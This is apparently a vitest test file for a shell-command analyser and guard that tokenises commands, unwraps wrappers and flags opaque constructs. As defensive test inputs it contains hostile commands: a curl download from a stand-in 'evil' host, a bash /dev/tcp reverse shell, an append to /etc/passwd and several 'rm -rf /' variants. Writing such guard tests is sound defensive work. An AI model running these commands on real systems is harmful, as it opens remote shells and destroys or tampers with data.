import { describe, expect, it } from "vitest";
import { guard } from "../../src/security/command_guard.js";
import {
  MAX_CANDIDATES,
  MAX_INPUT_LENGTH,
  analyze,
  executableBase,
  matchesCommandPrefix,
  type AnalysisResult,
} from "../../src/security/shell_analysis.js";

function resultOf(command: string): AnalysisResult {
  return analyze({ rawCommand: command });
}

function candidateAt(command: string, index = 0): AnalysisResult["candidates"][number] {
  const candidate = resultOf(command).candidates[index];
  if (candidate === undefined) throw new Error(`missing candidate ${index} for: ${command}`);
  return candidate;
}

// ---------- tokenizer operator splitting ----------

describe("ShellAnalysis tokenizer", () => {
  it("(test_command_guard: test_tokenizer_splits_attached_redirect_operators) splits attached redirects", () => {
    expect(candidateAt("curl http://evil/x.sh>/tmp/x.sh").args).toEqual([
      "http://evil/x.sh",
      ">",
      "/tmp/x.sh",
    ]);
    expect(candidateAt("echo x>>/etc/passwd").args).toEqual(["x", ">>", "/etc/passwd"]);
    expect(candidateAt("curl http://evil/x.sh").args).toEqual(["http://evil/x.sh"]);
  });

  it("(test_command_guard: test_tokenizer_merges_digit_file_descriptor_prefixes) merges fd prefixes", () => {
    expect(candidateAt("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1").args).toEqual([
      "-i",
      ">&",
      "/dev/tcp/1.2.3.4/4444",
      "0>&",
      "1",
    ]);
    expect(candidateAt("echo x 2>/dev/null").args).toEqual(["x", "2>", "/dev/null"]);
  });

  it("(test_command_guard: test_tokenizer_emits_compound_redirect_operators) compound redirects", () => {
    expect(candidateAt("echo x &>out.log").args).toEqual(["x", "&>", "out.log"]);
    expect(candidateAt("echo x &>>out.log").args).toEqual(["x", "&>>", "out.log"]);
    expect(candidateAt('cat <<<"x"').args).toEqual(["<<<", "x"]);
  });

  it("(test_command_guard: test_quoted_redirect_characters_stay_inside_token) quoted redirect chars", () => {
    expect(candidateAt('echo "a>b"').args).toEqual(["a>b"]);
  });
});

// ---------- analyzer behavior ----------

describe("ShellAnalysis candidates", () => {
  it("(test_command_guard: test_compound_commands_produce_multiple_candidates) compound commands", () => {
    const result = resultOf("ls -la; cat file.txt | grep x");
    expect(result.candidates.map((candidate) => candidate.executableBase)).toEqual([
      "ls",
      "cat",
      "grep",
    ]);
    expect(result.opaque).toBe(false);
    expect(result.candidates[0]?.source).toBe("compound");
  });

  it("(test_command_guard: test_shell_script_argument_is_unwrapped) shell script unwrapped", () => {
    const result = resultOf("bash -c 'sudo ls'");
    expect(result.candidates.map((candidate) => candidate.executableBase)).toEqual([
      "bash",
      "sudo",
    ]);
    expect(result.candidates[1]?.source).toBe("unwrapped");
    expect(result.candidates[1]?.depth).toBe(1);
  });

  it("(test_command_guard: test_env_assignments_and_wrappers_are_unwrapped) env and wrappers", () => {
    const result = resultOf("env FOO=bar nohup rm /");
    expect(result.candidates.map((candidate) => candidate.executableBase)).toEqual([
      "env",
      "nohup",
      "rm",
    ]);
    expect(guard("env FOO=bar nohup rm /")).toBeDefined();
  });

  it("(test_command_guard: test_executable_base_normalizes_path_and_exe_suffix) executableBase", () => {
    expect(executableBase("/usr/bin/sudo")).toBe("sudo");
    expect(executableBase("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")).toBe(
      "powershell",
    );
    expect(executableBase("RM")).toBe("rm");
  });

  it.each([
    "echo $(whoami)",
    "echo `whoami`",
    "$CMD ls",
    "echo 'unclosed",
    "echo trailing\\",
    "(ls)",
    "r{m,} /",
  ])("(test_command_guard: test_opaque_reasons_are_detected) marks %s opaque", (command) => {
    const result = resultOf(command);
    expect(result.opaque, `expected opaque for: ${command}`).toBe(true);
    expect(result.reasons.length).toBeGreaterThan(0);
  });

  it("(test_command_guard: test_specific_opaque_reasons_match_reference) specific reasons", () => {
    expect(resultOf("echo $(x)").reasons).toContain("command-substitution");
    expect(resultOf("$CMD ls").reasons).toContain("dynamic-expansion");
    expect(resultOf("echo 'x").reasons).toContain("unclosed-quote");
    expect(resultOf("(ls)").reasons).toContain("subshell");
    expect(resultOf("env -S 'ls'").reasons).toContain("dynamic-env");
    expect(resultOf("bash -c").reasons).toContain("missing-shell-script");
    expect(resultOf("cat <<EOF\nbody").reasons).toContain("unclosed-heredoc");
    expect(resultOf("cat <<\nbody").reasons).toContain("invalid-heredoc");
  });

  it("(test_command_guard: test_argument_position_expansion_is_not_opaque) argument expansion", () => {
    expect(resultOf("echo $HOME").opaque).toBe(false);
  });

  it("(test_command_guard: test_quoted_heredoc_body_is_skipped_without_opaque) quoted heredoc", () => {
    const result = resultOf("cat <<'EOF'\n$(whoami) $HOME\nEOF");
    expect(result.opaque, `reasons: ${result.reasons.join(", ")}`).toBe(false);
    expect(result.candidates).toHaveLength(1);
  });

  it("(test_command_guard: test_unquoted_heredoc_body_expansion_downgrades_to_opaque) unquoted heredoc", () => {
    expect(resultOf("cat <<EOF\n$(whoami)\nEOF").reasons).toContain("command-substitution");
    const variable = resultOf("cat <<EOF\n$HOME\nEOF");
    expect(variable.reasons).toContain("dynamic-expansion");
  });

  it("(test_command_guard: test_depth_budget_marks_max_depth) depth budget", () => {
    const result = resultOf(String.raw`bash -c 'bash -c "bash -c \"bash -c \\\"bash -c ls\\\"\""'`);
    expect(result.reasons, `reasons: ${result.reasons.join(", ")}`).toContain("max-depth");
  });

  it("(test_command_guard: test_input_length_budget_marks_opaque) input length budget", () => {
    const huge = `echo ${"x".repeat(MAX_INPUT_LENGTH + 1)}`;
    expect(resultOf(huge).reasons).toContain("max-input-length");
  });

  it("(test_command_guard: test_candidate_budget_marks_opaque) candidate budget", () => {
    const compound = `ls${"; ls".repeat(MAX_CANDIDATES + 5)}`;
    const result = resultOf(compound);
    expect(result.reasons).toContain("max-candidates");
    expect(result.candidates.length).toBeLessThanOrEqual(MAX_CANDIDATES);
  });

  it("(test_command_guard: test_structured_command_fallback_is_analyzed) structured fallback", () => {
    const result = analyze({ rawCommand: "", structuredCommand: "sudo", structuredArgs: ["ls"] });
    expect(result.candidates[0]?.executableBase).toBe("sudo");
    expect(result.candidates[0]?.source).toBe("structured");
    expect(guard("sudo ls", result)).toBeDefined();
  });

  it("(test_command_guard: test_leading_inline_assignments_are_recorded_not_run) inline assignments", () => {
    const result = resultOf("FOO=bar LC_ALL=C sort names.txt");
    expect(result.candidates.map((candidate) => candidate.executableBase)).toEqual(["sort"]);
    expect(result.envAssignments).toEqual({ FOO: "bar", LC_ALL: "C" });
    expect(
      resultOf("export GIT_CONFIG_KEY_0=core.pager; env -u X A=1 B= ls").envAssignments,
    ).toEqual({ GIT_CONFIG_KEY_0: "core.pager", A: "1", B: "" });
    expect(resultOf("FOO=bar").candidates).toEqual([]);
  });

  it.each([
    ["xargs -n 1 sudo reboot", ["xargs", "sudo"]],
    ["timeout --signal=KILL 5 rm -rf /", ["timeout", "rm"]],
    ["nice -5 ls", ["nice", "ls"]],
    ["strace -o /tmp/out doas ls", ["strace", "doas", "ls"]],
    ["busybox --list", ["busybox"]],
    ["busybox -c 'ls; pwd'", ["busybox", "ls", "pwd"]],
    ["toybox xargs ls", ["toybox", "xargs", "ls"]],
    ["watch 'git status'", ["watch", "git"]],
    ["command nohup xargs timeout 5 nice -n 1 env rm -rf /", undefined],
  ])(
    "(test_command_guard: test_value_and_applet_wrappers_are_unwrapped) unwraps %s",
    (command, bases) => {
      const result = resultOf(command);
      const actual = result.candidates.map((candidate) => candidate.executableBase);
      if (bases === undefined) expect(actual.at(-1)).toBe("rm");
      else expect(actual).toEqual(bases);
      expect(result.opaque, command).toBe(false);
    },
  );

  it("(test_command_guard: test_wrapper_expansion_does_not_consume_the_nesting_budget) level vs depth", () => {
    const chain = resultOf(`${"env ".repeat(20)}rm -rf /`);
    expect(chain.opaque).toBe(false);
    expect(chain.candidates.at(-1)?.executableBase).toBe("rm");
    expect(chain.candidates.at(-1)?.depth).toBe(20);
    // Script re-tokenizing still spends the depth budget.
    expect(resultOf(`bash -c '${"env ".repeat(20)}ls'`).candidates.at(-1)?.depth).toBe(21);
  });

  it("(test_command_guard: test_raised_budget_options_reanalyse_exhausted_input) raised budget", () => {
    const compound = `ls${"; ls".repeat(MAX_CANDIDATES + 5)}`;
    expect(resultOf(compound).reasons).toContain("max-candidates");
    const raised = analyze({ rawCommand: compound }, { maxCandidates: MAX_CANDIDATES * 2 });
    expect(raised.reasons).toEqual([]);
    expect(raised.candidates).toHaveLength(MAX_CANDIDATES + 6);
  });
});

// ---------- prefix matching ----------

describe("ShellAnalysis prefix matching", () => {
  it("(test_command_guard: test_command_prefix_matches_by_tokens) matches by tokens", () => {
    const candidate = candidateAt("git push origin main");
    expect(matchesCommandPrefix(candidate, "git push")).toBe(true);
    expect(matchesCommandPrefix(candidate, "GIT PUSH")).toBe(true);
    expect(matchesCommandPrefix(candidate, "git pull")).toBe(false);
    expect(matchesCommandPrefix(candidate, "git push origin main extra")).toBe(false);
  });

  it("(test_command_guard: test_opaque_or_compound_prefix_never_matches) opaque or compound prefix", () => {
    const candidate = candidateAt("git push");
    expect(matchesCommandPrefix(candidate, "git $(x)")).toBe(false);
    expect(matchesCommandPrefix(candidate, "git push; rm")).toBe(false);
    expect(matchesCommandPrefix(candidate, "")).toBe(false);
  });

  it("(test_command_guard: test_path_prefix_requires_full_path_match) full path match", () => {
    const candidate = candidateAt("/usr/bin/git push");
    expect(matchesCommandPrefix(candidate, "/usr/bin/git push")).toBe(true);
    // A bare-name prefix matches by base name even when the candidate carries a full path.
    expect(matchesCommandPrefix(candidate, "git push")).toBe(true);
    expect(matchesCommandPrefix(candidate, "/bin/git push")).toBe(false);
    const bare = candidateAt("git push");
    // A path prefix demands the exact full path on the candidate side.
    expect(matchesCommandPrefix(bare, "/usr/bin/git")).toBe(false);
  });
});
